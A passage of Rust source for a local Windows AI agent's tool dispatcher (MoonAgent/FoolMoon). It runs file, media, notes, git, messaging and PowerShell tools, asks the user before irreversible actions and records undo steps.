//! MoonAgent's tools: what the local model can actually do on this PC.
//!
//! `schema()` is the OpenAI-style tool list sent with every request, `describe()` turns a call
//! into a short title for the notch, and `run()` does the work. Anything that cannot be undone
//! (deleting, overwriting, power actions, PowerShell) asks the user in the notch first.
//!
//! The work is split by kind: `schema` (the tool list and titles), `shell` (which PowerShell only
//! reads), `sys` (folders, programs, the registry), `browser`, `web` (pages, search, weather),
//! `music` and `files`.

use crate::text::Fold;
use crate::Lock;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::{BufRead, BufReader};
use std::os::windows::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicU8, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};
use tauri::Manager;
use windows::core::{HSTRING, PCWSTR, PWSTR};
use windows::Win32::System::Registry::{RegCloseKey, RegEnumKeyExW, RegGetValueW, RegOpenKeyExW, HKEY, HKEY_CLASSES_ROOT, HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ, RRF_RT_REG_SZ};

mod browser;
mod files;
mod music;
mod office;
pub(crate) use office::pdf_pages;
mod paper;
mod schema;
mod shell;
pub(crate) mod site;
mod sys;
mod research;
mod web;
pub use schema::*;
pub use shell::*;
pub use files::by_ffmpeg;
pub use sys::*;
pub use web::*;
pub(crate) use browser::browser_name;
pub(crate) use music::*;
use browser::*;
pub(crate) use browser::is_browser;
use files::*;
pub(crate) use research::app_agent;
use research::*;

const NO_WINDOW: u32 = 0x0800_0000;
/* ---------- small helpers shared with moon/ ---------- */

/// Language chosen in the settings: 0 = follow Windows, 1 = Turkish, 2 = English.
pub static LANG: AtomicU8 = AtomicU8::new(0);

/// True when FoolMoon speaks Turkish: the user's choice, otherwise Windows' display language.
pub fn tr() -> bool {
    static SYSTEM: OnceLock<bool> = OnceLock::new();
    match LANG.load(Ordering::Relaxed) {
        1 => true,
        2 => false,
        // (the tests are run in both languages: FOOLMOON_TEST_LANG=en)
        _ => *SYSTEM.get_or_init(|| if let Some(l) = std::env::var("FOOLMOON_TEST_LANG").ok().filter(|_| cfg!(test)) { l == "tr" } else { (unsafe { windows::Win32::Globalization::GetUserDefaultUILanguage() } & 0x3ff) == 0x1f }),
    }
}

pub(crate) fn t(tr_text: &str, en_text: &str) -> String {
    if tr() { tr_text.to_string() } else { en_text.to_string() }
}

/// Local date and time for the system prompt, e.g. "2026-12-05 14:03, Saturday".
pub fn now_text() -> String {
    let n = unsafe { windows::Win32::System::SystemInformation::GetLocalTime() };
    let days_tr = ["Pazar", "Pazartesi", "Salı", "Çarşamba", "Perşembe", "Cuma", "Cumartesi"];
    let days_en = ["Sunday", "Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday"];
    let d = n.wDayOfWeek as usize % 7;
    format!("{}-{:02}-{:02} {:02}:{:02}, {}", n.wYear, n.wMonth, n.wDay, n.wHour, n.wMinute, if tr() { days_tr[d] } else { days_en[d] })
}

fn s<'a>(a: &'a Value, k: &str) -> &'a str {
    a.get(k).and_then(|v| v.as_str()).unwrap_or("").trim()
}
fn b(a: &Value, k: &str) -> bool {
    match a.get(k) {
        Some(Value::Bool(v)) => *v,
        Some(Value::String(v)) => v == "true" || v == "1",
        _ => false,
    }
}
fn n(a: &Value, k: &str) -> Option<f64> {
    match a.get(k) {
        Some(Value::Number(v)) => v.as_f64(),
        Some(Value::String(v)) => v.trim().replace(',', ".").parse().ok(),
        _ => None,
    }
}

fn ask(call_id: &str, name: &str, args: &Value) -> Result<(), String> {
    let kind = describe(name, args).1;
    if crate::moon::ask_for(name, call_id, &question(name, args), kind, args) {
        Ok(())
    } else {
        Err(t("Kullanıcı izin vermedi.", "The user denied permission."))
    }
}

/// What a permission card asks, as short as it can be: "Spotify kapatılsın mı?".
pub fn question(name: &str, a: &Value) -> String {
    let app = s(a, "name");
    // what would go with it is said when it is more than the one window
    let going = if name == "close_app" { crate::procs::would_close(app) } else { Vec::new() };
    let going = if going.len() > 1 || going.iter().any(|t| !t.fold().contains(&app.fold())) {
        let more = if going.len() > 4 { format!(" +{}", going.len() - 4) } else { String::new() };
        format!(" ({}{more})", going.iter().take(4).map(|t| short(t)).collect::<Vec<_>>().join(" · "))
    } else {
        String::new()
    };
    let (trq, enq) = match name {
        "close_app" if b(a, "force") => (format!("{app} zorla kapatılsın mı?{going}"), format!("Force {app} to close?{going}")),
        "close_app" => (format!("{app} kapatılsın mı?{going}"), format!("Close {app}?{going}")),
        "delete_path" => (format!("{} silinsin mi?", short(s(a, "path"))), format!("Delete {}?", short(s(a, "path")))),
        "empty_recycle_bin" => ("Geri dönüşüm kutusu boşaltılsın mı?".into(), "Empty the Recycle Bin?".into()),
        "system_power" => {
            let (x, y) = match s(a, "action") {
                "sleep" => ("Uyku moduna geçilsin mi?", "Go to sleep?"),
                "restart" => ("Yeniden başlatılsın mı?", "Restart now?"),
                "shutdown" => ("Bilgisayar kapatılsın mı?", "Shut down now?"),
                _ => ("Oturum kapatılsın mı?", "Sign out now?"),
            };
            (x.to_string(), y.to_string())
        }
        "wait_for" => crate::waits::in_words(s(a, "sentence")).map(|w| (format!("Kurulsun mu? {w}"), format!("Set this up? {w}"))).unwrap_or_else(|| ("Bu kurulsun mu?".into(), "Set this up?".into())),
        "write_text" => (format!("{} yazılsın mı?", short(s(a, "path"))), format!("Write {}?", short(s(a, "path")))),
        "word_write" => (format!("{} yazılsın mı?", short(s(a, "path"))), format!("Write {}?", short(s(a, "path")))),
        "site_make" => (format!("“{}” sitesi yapılsın mı?", short(s(a, "name"))), format!("Make the website “{}”?", short(s(a, "name")))),
        "site_change" => ("Site elle değiştirilmiş. Yine de değiştirilsin mi? Elle yapılanlar gider.".into(), "The site was changed by hand. Change it anyway? What was done by hand goes.".into()),
        "patch_file" => (format!("{} değiştirilsin mi?", short(s(a, "path"))), format!("Change {}?", short(s(a, "path")))),
        "project_run" => {
            let cmd = path(s(a, "folder")).ok().and_then(|f| crate::code::command_for(&f, s(a, "action"))).unwrap_or_default();
            (format!("“{cmd}” çalışsın mı? Projenin kendi betikleri çalışır."), format!("Run “{cmd}”? The project's own scripts will run."))
        }
        "git_commit" => {
            let files = path(s(a, "folder")).ok().map(|f| crate::code::changed(&f)).unwrap_or_default();
            let n = files.len();
            let shown = files.iter().take(8).cloned().collect::<Vec<_>>().join(", ");
            let more = if n > 8 { format!(" +{}", n - 8) } else { String::new() };
            (format!("Bu {n} dosyadaki değişiklikler commit'lensin mi? {shown}{more}"), format!("Commit the changes in these {n} files? {shown}{more}"))
        },
        "open_path" => (format!("{} açılsın mı? Program ya da betikse çalışır.", short(s(a, "path"))), format!("Open {}? A program or script will run.", short(s(a, "path")))),
        "run_powershell" => ("Bu PowerShell komutu çalışsın mı?".into(), "Run this PowerShell command?".into()),
        "open_url" => (format!("{} açılsın mı?", host_of(s(a, "url"))), format!("Open {}?", host_of(s(a, "url")))),
        _ => return describe(name, a).0,
    };
    if tr() {
        trq
    } else {
        enq
    }
}

/// The tools that open the user's browser, when the user's words did not ask for it
/// (guard::wants_browser): the same answer is found behind the scenes instead, and the browser
/// stays as it is. None when the tool runs as asked.
fn without_browser(call_id: &str, name: &str, a: &Value) -> Option<Result<String, String>> {
    if !matches!(name, "open_search_page" | "open_url" | "youtube_play" | "open_app" | "focus_app" | "type_text") || crate::guard::wants_browser() {
        return None;
    }
    let note = |r: Result<String, String>| r.map(|x| format!("{}\n\n{x}", t("(Tarayıcı açılmadı; kullanıcı açmanı istemedi. Bulunanlar:)", "(The browser was not opened; the user did not ask for it. What was found:)")));
    Some(match name {
        "open_search_page" => note(search_web(s(a, "query"))),
        "open_url" => note(run(call_id, "read_page", &json!({"url": s(a, "url")}))),
        "youtube_play" => youtube_found(s(a, "query")),
        "type_text" => Err(crate::computer::browser_free().err()?),
        _ if names_browser(s(a, "name")) => Err(t(
            "Kullanıcı tarayıcıyı istemedi: bir şeyi öğrenmek için search_web ve read_page kullan, tarayıcıyı açma.",
            "The user did not ask for the browser: to find something out use search_web and read_page, without opening it.",
        )),
        _ => return None,
    })
}

/// Runs one tool call. Ok/Err text both go back to the model.
/// `why` with what there is instead, for a model to choose from.
fn with_list(why: String, head: String, all: &[String]) -> String {
    if all.is_empty() { why } else { format!("{why} {head}: {}.", all.join(", ")) }
}
fn open_now(why: String) -> String {
    with_list(why, t("Açık olanlar", "Open now"), &crate::procs::open_names())
}

pub fn run(call_id: &str, name: &str, a: &Value) -> Result<String, String> {
    if crate::computer::describe(name, a).is_some() {
        return crate::computer::run(call_id, name, a);
    }
    if name.starts_with("mcp__") {
        return crate::mcp::run(call_id, name, a);
    }
    if let Some(why) = crate::perms::refused(name) {
        return Err(why);
    }
    if let Some(r) = without_browser(call_id, name, a) {
        return r;
    }
    if matches!(name, "play_music" | "youtube_play") && crate::guard::only_stop() {
        return Err(t("Kullanıcı bir şeyi durdurmanı istedi, çalmanı değil. Hiçbir şey başlatma; durdurmak için media aracını pause ile kullan.", "The user asked you to stop something, not to play anything. Start nothing; to stop, call media with pause."));
    }
    match name {
        "play_music" => {
            let mut q = s(a, "query").trim().to_string();
            if q.is_empty() {
                q = crate::music::favorite().ok_or_else(|| t("Favori müziğini henüz bilmiyorum: ne çalayım? Bir şarkı ya da sanatçı söylersen öğrenirim.", "I do not know your favourite music yet: what should I play? Tell me a song or an artist and I will learn."))?;
            }
            if s(a, "app").eq_ignore_ascii_case("spotify") {
                return spotify(&q);
            }
            let app = s(a, "app");
            let player = app.eq_ignore_ascii_case("player") || (!app.eq_ignore_ascii_case("browser") && crate::settings::stored().music_player);
            if !player {
                return browser_music(&q, s(a, "browser"));
            }
            crate::player::play(crate::moon::app().ok_or("no app")?, &q)
        }
        "youtube_play" => youtube(s(a, "query"), s(a, "browser"), b(a, "private")),
        "open_url" => {
            let u = s(a, "url");
            let url = if u.contains("://") { u.to_string() } else { format!("https://{u}") };
            if !(url.starts_with("http://") || url.starts_with("https://")) {
                return Err(t("Yalnızca http/https adresleri açılır; dosyalar için open_path kullan.", "Only http/https URLs; use open_path for files."));
            }
            open_in(&url, s(a, "browser"), b(a, "private"))
        }
        "browser_do" => crate::intent::tabs::by_model(s(a, "do"), s(a, "what")),
        "open_search_page" => {
            let q = s(a, "query");
            let engine = s(a, "engine").fold();
            let url = search_url(&engine, q);
            open_in(&url, s(a, "browser"), b(a, "private"))
        }
        "list_browsers" => {
            let def = default_browser().map(|b| b.exe);
            let list: Vec<String> = browsers().into_iter().map(|b| if Some(&b.exe) == def.as_ref() { format!("{} (default)", b.name) } else { b.name }).collect();
            Ok(if list.is_empty() { t("Tarayıcı bulunamadı.", "No browsers found.") } else { list.join(", ") })
        }
        "open_app" => open_app(s(a, "name")),
        "start_game" => crate::games::start(call_id, s(a, "name"), a["wait"].as_bool().unwrap_or(true), a["minutes"].as_u64().unwrap_or(6)),
        "list_games" => Ok(crate::games::list_text()),
        "list_dir" => {
            let p = office::meant(path(s(a, "path"))?);
            if !p.exists() {
                return Err(office::gone(&p));
            }
            list_dir(&p)
        }
        "make_dir" => {
            let p = path(s(a, "path"))?;
            let made = crate::undo::first_missing(&p);
            std::fs::create_dir_all(&p).map_err(|e| e.to_string())?;
            if let Some(top) = made {
                crate::undo::record(&describe(name, a).0, crate::undo::Op::Created { path: top });
            }
            Ok(t(&format!("Oluşturuldu: {}", p.display()), &format!("Created {}", p.display())))
        }
        "move_path" | "copy_path" => {
            let from = path(s(a, "from"))?;
            if !from.exists() {
                return Err(office::gone(&from));
            }
            let (text, target) = move_copy(name == "copy_path", &from, &path(s(a, "to"))?)?;
            let op = if name == "copy_path" { crate::undo::Op::Created { path: target } } else { crate::undo::Op::Moved { from, to: target } };
            crate::undo::record(&describe(name, a).0, op);
            Ok(text)
        }
        "delete_path" => {
            let p = path(s(a, "path"))?;
            if !p.exists() {
                return Err(office::gone(&p));
            }
            if p.parent().is_none() || p == home() || folders().iter().any(|f| f.2 == p) {
                return Err(t("Bu klasör silinemez.", "That folder cannot be deleted."));
            }
            ask(call_id, name, a)?;
            crate::files::trash(&p.to_string_lossy())?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Trashed { path: p.clone() });
            Ok(t(&format!("Geri dönüşüm kutusuna taşındı: {}", p.display()), &format!("Moved to the Recycle Bin: {}", p.display())))
        }
        "find_files" => {
            crate::files::start();
            let lim = n(a, "limit").unwrap_or(20.0).clamp(1.0, 100.0) as usize;
            let hits = crate::files::search(s(a, "query"), lim);
            if hits.is_empty() {
                let ready = crate::files::status().ready;
                return Ok(if ready { t("Eşleşen dosya yok.", "No matching files.") } else { t("Dosya dizini henüz hazırlanıyor; biraz sonra tekrar dene.", "The file index is still being built; try again shortly.") });
            }
            Ok(hits.iter().map(|h| if h.dir { format!("{}\\", h.path) } else { h.path.clone() }).collect::<Vec<_>>().join("\n"))
        }
        "enable_tools" => {
            if s(a, "domain") != "coding" {
                return Err(t("Bilinmeyen araç grubu.", "Unknown tool group."));
            }
            crate::code::enable();
            Ok(t("Kodlama araçları açık: code_search, read_lines, patch_file, project_run, git_inspect, git_commit.", "Coding tools are on: code_search, read_lines, patch_file, project_run, git_inspect, git_commit."))
        }
        "code_search" => crate::code::search(&crate::code::folder(path(s(a, "folder"))?)?, s(a, "query"), s(a, "ext")),
        "read_lines" => {
            let from = n(a, "from").unwrap_or(1.0).max(1.0) as usize;
            let to = n(a, "to").map(|v| v.max(1.0) as usize).unwrap_or(from + 199);
            crate::code::read_lines(&path(s(a, "path"))?, from, to)
        }
        "patch_file" => {
            let p = path(s(a, "path"))?;
            let raw = |k: &str| a.get(k).and_then(|v| v.as_str()).unwrap_or("").to_string();
            // read and written back in the file's own encoding: UTF-16 and ANSI files are text too
            let bytes = std::fs::read(&p).map_err(|e| e.to_string())?;
            if !crate::text::utf16_marked(&bytes) && bytes.iter().take(8000).any(|&c| c == 0) {
                return Err(t("Bu bir metin dosyası değil.", "That is not a text file."));
            }
            let how = crate::text::stored(&bytes);
            let (changed, count) = crate::code::apply(&crate::text::decode(&bytes, None), &raw("old"), &raw("new"), b(a, "all"))?;
            ask(call_id, name, a)?;
            let undo = crate::undo::backup(&p).map(|backup| crate::undo::Op::Overwrote { path: p.clone(), backup });
            std::fs::write(&p, crate::text::encode(&changed, how, true)).map_err(|e| e.to_string())?;
            if let Some(op) = undo {
                crate::undo::record(&describe(name, a).0, op);
            }
            Ok(t(&format!("{} yerde değiştirildi: {}", count, p.display()), &format!("Changed {count} place(s) in {}", p.display())))
        }
        "project_run" => {
            let f = crate::code::folder(path(s(a, "folder"))?)?;
            ask(call_id, name, a)?;
            crate::code::project_run(&f, s(a, "action"))
        }
        "git_inspect" => crate::code::git_inspect(&crate::code::folder(path(s(a, "folder"))?)?, s(a, "what")),
        "git_commit" => {
            let f = crate::code::folder(path(s(a, "folder"))?)?;
            ask(call_id, name, a)?;
            crate::code::git_commit(&f, s(a, "message"))
        }
        "read_text" => {
            let p = office::meant(path(s(a, "path"))?);
            if !p.exists() {
                return Err(office::gone(&p));
            }
            if p.is_dir() {
                return Err(t("Bu bir klasör; içindekiler için list_dir kullan.", "That is a folder; use list_dir for what is in it."));
            }
            if let Some(r) = office::read(&p) {
                return r.map(|x| if x.chars().count() > 20_000 { format!("{}\n[...]", x.chars().take(20_000).collect::<String>()) } else { x });
            }
            // 20 000 characters are shown at most; a few megabytes are plenty to find them
            let mut bytes = Vec::new();
            std::fs::File::open(&p).and_then(|f| std::io::Read::read_to_end(&mut std::io::Read::take(f, 4 << 20), &mut bytes)).map_err(|e| e.to_string())?;
            if !crate::text::utf16_marked(&bytes) && bytes.iter().take(8000).any(|&c| c == 0) {
                return Err(t("Bu bir metin dosyası değil.", "That is not a text file."));
            }
            let text = crate::text::decode(&bytes, None);
            let mut out: String = text.chars().take(20_000).collect();
            if out.len() < text.len() {
                out.push_str("\n[...]");
            }
            Ok(out)
        }
        "write_text" => {
            let p = path(s(a, "path"))?;
            let content = a.get("content").and_then(|v| v.as_str()).unwrap_or("");
            let append = b(a, "append");
            if p.is_dir() {
                return Err(t("Bu bir klasör.", "That is a folder."));
            }
            if (p.exists() && !append) || runs_on_its_own(&p) {
                ask(call_id, name, a)?;
            }
            // how to put it back: the old file is copied aside, a new one goes to the Recycle Bin
            let undo = if !p.exists() {
                Some(crate::undo::Op::Created { path: crate::undo::first_missing(&p).unwrap_or_else(|| p.clone()) })
            } else if append {
                std::fs::metadata(&p).ok().map(|m| crate::undo::Op::Appended { path: p.clone(), len: m.len() })
            } else {
                crate::undo::backup(&p).map(|backup| crate::undo::Op::Overwrote { path: p.clone(), backup })
            };
            if let Some(d) = p.parent() {
                std::fs::create_dir_all(d).map_err(|e| e.to_string())?;
            }
            if append {
                use std::io::{Read, Write};
                // added in the file's own encoding and line endings
                let mut head = Vec::new();
                if let Ok(f) = std::fs::File::open(&p) {
                    let _ = f.take(1 << 20).read_to_end(&mut head);
                }
                let how = crate::text::stored(&head);
                let crlf = crate::text::decode(&head, None).contains("\r\n");
                let piece = if crlf { content.replace("\r\n", "\n").replace('\n', "\r\n") } else { content.to_string() };
                let mut file = std::fs::OpenOptions::new().create(true).append(true).open(&p).map_err(|e| e.to_string())?;
                file.write_all(&crate::text::encode(&piece, how, head.is_empty())).map_err(|e| e.to_string())?;
            } else {
                std::fs::write(&p, content).map_err(|e| e.to_string())?;
            }
            if let Some(op) = undo {
                crate::undo::record(&describe(name, a).0, op);
            }
            if !append {
                crate::cards::file(&p);
            }
            Ok(t(&format!("Yazıldı: {}", p.display()), &format!("Wrote {}", p.display())))
        }
        "word_write" => paper::word_write(call_id, a),
        "word_add" => paper::word_add(call_id, a),
        "site_make" => site::site_make(call_id, a),
        "site_change" => site::site_change(call_id, a),
        "open_path" => {
            let p = office::meant(path(s(a, "path"))?);
            if !p.exists() {
                return Err(office::gone(&p));
            }
            // opening a program or a script runs it
            if !only_shown(&p) || p.to_string_lossy().starts_with("\\\\") {
                ask(call_id, name, a)?;
            }
            crate::shell::open(&p.to_string_lossy(), "open")?;
            Ok(t(&format!("Açıldı: {}", p.display()), &format!("Opened {}", p.display())))
        }
        "reveal_path" => {
            let p = office::meant(path(s(a, "path"))?);
            if !p.exists() {
                return Err(office::gone(&p));
            }
            crate::shell::reveal(&p)?;
            Ok(t("Explorer'da gösterildi.", "Shown in Explorer."))
        }
        "convert_file" => convert(call_id, &office::meant(path(s(a, "path"))?), s(a, "format"), s(a, "output")),
        "download_media" => download(call_id, s(a, "url"), s(a, "kind") == "audio", s(a, "folder")),
        "media" if s(a, "action") == "set-output" => outputs(Some(s(a, "device"))),
        "media" if s(a, "action") == "list-outputs" => outputs(None),
        "media" => media(s(a, "action"), n(a, "percent")),
        "system_power" => {
            let act = s(a, "action");
            if act != "lock" {
                ask(call_id, name, a)?;
            }
            crate::system::power(act)?;
            Ok(t("Tamam.", "Done."))
        }
        "empty_recycle_bin" => {
            ask(call_id, name, a)?;
            crate::system::empty_recycle_bin()?;
            Ok(t("Geri dönüşüm kutusu boşaltıldı.", "The Recycle Bin is empty."))
        }
        "dark_mode" => {
            let dark = match s(a, "mode") {
                "dark" => true,
                "light" => false,
                _ => !crate::system::dark_mode(),
            };
            let was = crate::system::dark_mode();
            crate::system::set_dark_mode(dark)?;
            if was != dark {
                crate::undo::record(&describe(name, a).0, crate::undo::Op::DarkMode { was });
            }
            Ok(if dark { t("Koyu mod açık.", "Dark mode is on.") } else { t("Açık mod açık.", "Light mode is on.") })
        }
        "clipboard_get" => Ok(crate::snippets::clipboard_text().map(|c| c.chars().take(8000).collect()).unwrap_or_else(|| t("Panoda metin yok.", "No text on the clipboard."))),
        "clipboard_set" => {
            let was = crate::snippets::clipboard_text();
            if !crate::snippets::set_clipboard(s(a, "text")) {
                return Err(t("Pano meşgul.", "The clipboard is busy."));
            }
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Clipboard { was });
            Ok(t("Panoya kopyalandı.", "Copied to the clipboard."))
        }
        "type_text" => {
            if crate::settings::stored().computer_off {
                return Err(t("Bilgisayar kontrolü Ayarlar’da kapalı.", "Computer control is turned off in Settings."));
            }
            let text = a.get("text").and_then(|v| v.as_str()).unwrap_or("").to_string();
            crate::fg::restore();
            std::thread::sleep(Duration::from_millis(180));
            crate::snippets::type_plain(&text);
            Ok(t("Yazıldı.", "Typed."))
        }
        "window_layout" => {
            crate::wm::run(s(a, "layout"))?;
            Ok(t("Tamam.", "Done."))
        }
        "timer" => {
            let d = a.get("duration").map(|v| if let Some(x) = v.as_f64() { format!("{x}s") } else { v.as_str().unwrap_or("").to_string() }).unwrap_or_default();
            let secs = crate::system::parse_duration(&d).ok_or_else(|| t("Süre anlaşılamadı (ör. 5m, 90s).", "Could not read the duration (e.g. 5m, 90s)."))?;
            let app = crate::moon::app().ok_or("no app")?;
            let tm = crate::system::start_timer(app, secs, s(a, "label"));
            Ok(t(&format!("{} için {} saniyelik zamanlayıcı kuruldu.", tm.label, secs), &format!("Timer \"{}\" set for {} seconds.", tm.label, secs)))
        }
        "weather" => weather(s(a, "place")),
        "list_running_apps" => Ok(crate::procs::running_text(b(a, "background"), tr())),
        "close_app" => {
            // closing can lose unsaved work: always a short yes/no first
            ask(call_id, name, a)?;
            crate::procs::close(s(a, "name"), b(a, "force"), tr()).map_err(open_now)
        }
        "focus_app" => crate::procs::focus(s(a, "name"), tr()).map_err(open_now),
        "pc_slow" => Ok(crate::slow::said(&crate::slow::look(), tr())),
        "system_info" => Ok(crate::procs::system_text(tr())),
        "note_add" if crate::moonnotes::capture(s(a, "text")) => Ok(t("MoonNotes'ta Gelen kutusu'na eklendi.", "Added to the Inbox in MoonNotes.")),
        "note_add" => {
            let n = crate::notes::add_note(s(a, "text")).ok_or_else(|| t("Not boş.", "Empty note."))?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Note { id: n.id });
            Ok(t("Not kaydedildi.", "Note saved."))
        }
        "notes_read" => {
            let list = crate::notes::notes();
            // with MoonNotes the notes are there: its Inbox, then anything not moved yet
            let inbox = if crate::moonnotes::here() { crate::moonnotes::inbox_text().filter(|x| !x.trim().is_empty()) } else { None };
            if let Some(text) = inbox {
                let rest = list.iter().take(30).map(|n| format!("- {}", n.text.replace('\n', " "))).collect::<Vec<_>>().join("\n");
                return Ok(if rest.is_empty() { text } else { format!("{text}\n{rest}") });
            }
            Ok(if list.is_empty() { t("Henüz not yok.", "No notes yet.") } else { list.iter().take(60).map(|n| format!("- {}", n.text.replace('\n', " "))).collect::<Vec<_>>().join("\n") })
        }
        "todo_add" => {
            let due = match s(a, "due") {
                "" => None,
                d => Some(crate::intent::parse_local(d).ok_or_else(|| t("Tarih anlaşılamadı (YYYY-MM-DD HH:MM).", "Could not read the due time (YYYY-MM-DD HH:MM)."))?),
            };
            let x = crate::notes::add_todo(s(a, "text"), due).ok_or_else(|| t("Boş görev.", "Empty task."))?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Todo { id: x.id });
            Ok(t("Yapılacaklara eklendi.", "Added to the to-do list."))
        }
        "todos_list" => {
            let all = b(a, "all");
            let list: Vec<String> = crate::notes::todos()
                .into_iter()
                .filter(|x| all || !x.done)
                .map(|x| format!("- [{}] {}{}", if x.done { "x" } else { " " }, x.text, x.due.map(|d| format!(" ({})", crate::intent::local_text(d))).unwrap_or_default()))
                .collect();
            Ok(if list.is_empty() { t("Yapılacaklar listesi boş.", "The to-do list is empty.") } else { list.join("\n") })
        }
        "todo_done" => {
            let x = crate::notes::complete(s(a, "item")).ok_or_else(|| {
                let open: Vec<String> = crate::notes::todos().into_iter().filter(|x| !x.done).take(12).map(|x| x.text).collect();
                with_list(t("Böyle açık bir görev yok.", "No open to-do matches that."), t("Açık görevler", "Open to-dos"), &open)
            })?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::TodoDone { id: x.id.clone() });
            Ok(t(&format!("Tamamlandı: {}", x.text), &format!("Done: {}", x.text)))
        }
        "remember" => {
            crate::memory::add(s(a, "fact")).map_err(|_| t("Hatırlanacak bir şey yok.", "Nothing to remember."))?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Fact { text: crate::memory::stored_form(s(a, "fact")) });
            Ok(t("Kaydedildi; bundan sonra bunu bileceksin.", "Saved; you will know this from now on."))
        }
        "learn" => {
            crate::memory::learn(s(a, "lesson")).map_err(|_| t("Öğrenilecek bir şey yok.", "Nothing to learn."))?;
            crate::undo::record(&describe(name, a).0, crate::undo::Op::Fact { text: crate::memory::stored_form(s(a, "lesson")) });
            Ok(t("Öğrenildi; bir dahaki sefere böyle yapacaksın.", "Learned; next time you will do it this way."))
        }
        "set_persona" => {
            let before = crate::moon::persona_snapshot();
            let r = crate::moon::set_persona(a);
            if crate::moon::persona_snapshot() != before {
                crate::undo::record(&describe(name, a).0, crate::undo::Op::Persona { before });
            }
            Ok(r)
        }
        "forget" => {
            let gone = crate::memory::forget(s(a, "about"));
            if !gone.is_empty() {
                crate::undo::record(&describe(name, a).0, crate::undo::Op::Forgot { facts: gone.clone() });
            }
            let mut gone: Vec<String> = gone.into_iter().map(|f| f.text).collect();
            let screens = crate::intent::forget_screens(s(a, "about"));
            if !screens.is_empty() {
                gone.push(t(&format!("ekrandan saklanan {} şey", screens.len()), &format!("{} kept from the screen", screens.len())));
                crate::undo::record(&describe(name, a).0, crate::undo::Op::Dropped { ids: screens });
            }
            Ok(if gone.is_empty() { t("Böyle hatırlanan bir şey yok.", "Nothing like that is remembered.") } else { t(&format!("Unutuldu: {}", gone.join(" | ")), &format!("Forgotten: {}", gone.join(" | "))) })
        }
        "alarm" => {
            let when = format!("{} {}", if s(a, "date").is_empty() { "" } else { s(a, "date") }, s(a, "time"));
            let at = crate::intent::parse_local(when.trim()).or_else(|| crate::intent::next_clock(s(a, "time"))).ok_or_else(|| t("Saat anlaşılamadı (HH:MM).", "Could not read the time (HH:MM)."))?;
            let app = crate::moon::app().ok_or("no app")?;
            let tm = crate::system::start_alarm(app, at, s(a, "label"));
            Ok(t(&format!("Alarm kuruldu: {} ({}).", crate::intent::local_text(tm.ends), tm.label), &format!("Alarm set for {} ({}).", crate::intent::local_text(tm.ends), tm.label)))
        }
        "timers_list" => Ok(crate::intent::timers_text()),
        "wait_for" => {
            // the PC going off, or anything done later, is asked about when it is set up, unless the user said it just so
            if crate::waits::does_something(s(a, "sentence")) {
                ask(call_id, name, a)?;
            }
            crate::waits::make(s(a, "sentence"))
        }
        "timer_cancel" => crate::intent::cancel_text(s(a, "which")),
        "talks_find" => crate::meet::lines(s(a, "question")),
        "messages_recent" => Ok(crate::messages::recent_text(s(a, "app"), tr())),
        "send_message" => {
            crate::veil::shut()?;
            if crate::messages::chat_app(s(a, "app")).is_none() || s(a, "chat").trim().is_empty() || s(a, "text").trim().is_empty() {
                return Err(t("Uygulama, kişi ve mesaj gerekli.", "App, chat and text are required."));
            }
            ask(call_id, name, a)?;
            crate::messages::send(s(a, "app"), s(a, "chat"), s(a, "text"), tr())
        }
        "run_powershell" => {
            // a script can go online by itself
            crate::veil::shut()?;
            let script = s(a, "script");
            if script.is_empty() {
                return Err(t("Betik boş.", "Empty script."));
            }
            // a script that only looks runs freely, but not once something from outside was read:
            // then even looking could be a step of what that text asked for
            if !ps_read_only(script) || crate::guard::read_outside() || !ps_reader_agrees(script) {
                ask(call_id, name, a)?;
            }
            let mut c = Command::new("powershell.exe");
            c.args(["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command"]).arg(format!("[Console]::OutputEncoding=[Text.Encoding]::UTF8; {script}")).current_dir(home());
            let mut out = String::new();
            let (ok, err) = run_streaming(c, Some(Duration::from_secs(120)), |l| {
                if out.len() < 12_000 {
                    out.push_str(l);
                    out.push('\n');
                }
            })?;
            let mut r = out.trim().to_string();
            if !err.is_empty() {
                r.push_str(&format!("\n[stderr]\n{err}"));
            }
            if r.is_empty() {
                r = t("(çıktı yok)", "(no output)");
            }
            if ok { Ok(r) } else { Err(r) }
        }
        "read_page" => {
            let u = s(a, "url");
            let url = if u.contains("://") { u.to_string() } else { format!("https://{u}") };
            if !(url.starts_with("http://") || url.starts_with("https://")) {
                return Err(t("Yalnızca http/https adresleri okunur.", "Only http/https pages can be read."));
            }
            let html = get_public(&url)?;
            let title = between(&html, "<title", "</title>").map(|t| page_text(t.split_once('>').map(|x| x.1).unwrap_or(t))).unwrap_or_default();
            let mut text: String = page_text(&html).chars().take(15_000).collect();
            if text.trim().is_empty() {
                text = t("(Sayfada okunacak yazı yok; içerik büyük olasılıkla JavaScript ile yükleniyor.)", "(No readable text on the page; it is probably loaded with JavaScript.)");
            } else {
                crate::cards::source(&url, &title);
            }
            Ok(format!("{title}\n{url}\n\n{text}"))
        }
        // web_search was the browser's name before; a model that still calls it means to search,
        // and gets the results here instead of a browser opening in front of the user
        "search_web" | "web_search" => search_web(s(a, "query")),
        "find_products" => find_products(s(a, "query"), a["count"].as_u64().unwrap_or(8) as usize),
        "find_images" => find_images(s(a, "query"), a["count"].as_u64().unwrap_or(10) as usize),
        "look_up" => look_up(s(a, "topic")),
        "undo_last" => crate::undo::undo_last(true),
        "open_settings" => {
            let page = s(a, "page");
            let name = page_name(page, tr());
            if name.is_empty() {
                return Err(t(&format!("Ayarlarda “{page}” diye bir sayfa yok."), &format!("Settings has no page called “{page}”.")));
            }
            crate::open_settings(crate::moon::app().ok_or("no app")?, Some(page.into()))?;
            Ok(t(&format!("Ayarlar ▸ {name} açıldı."), &format!("Settings ▸ {name} is open.")))
        }
        "open_conversations" => {
            crate::open_chat_window(crate::moon::app().ok_or("no app")?)?;
            Ok(t("Sohbetler büyük pencerede açıldı.", "The conversations are open in a big window."))
        }
        "open_connections" => {
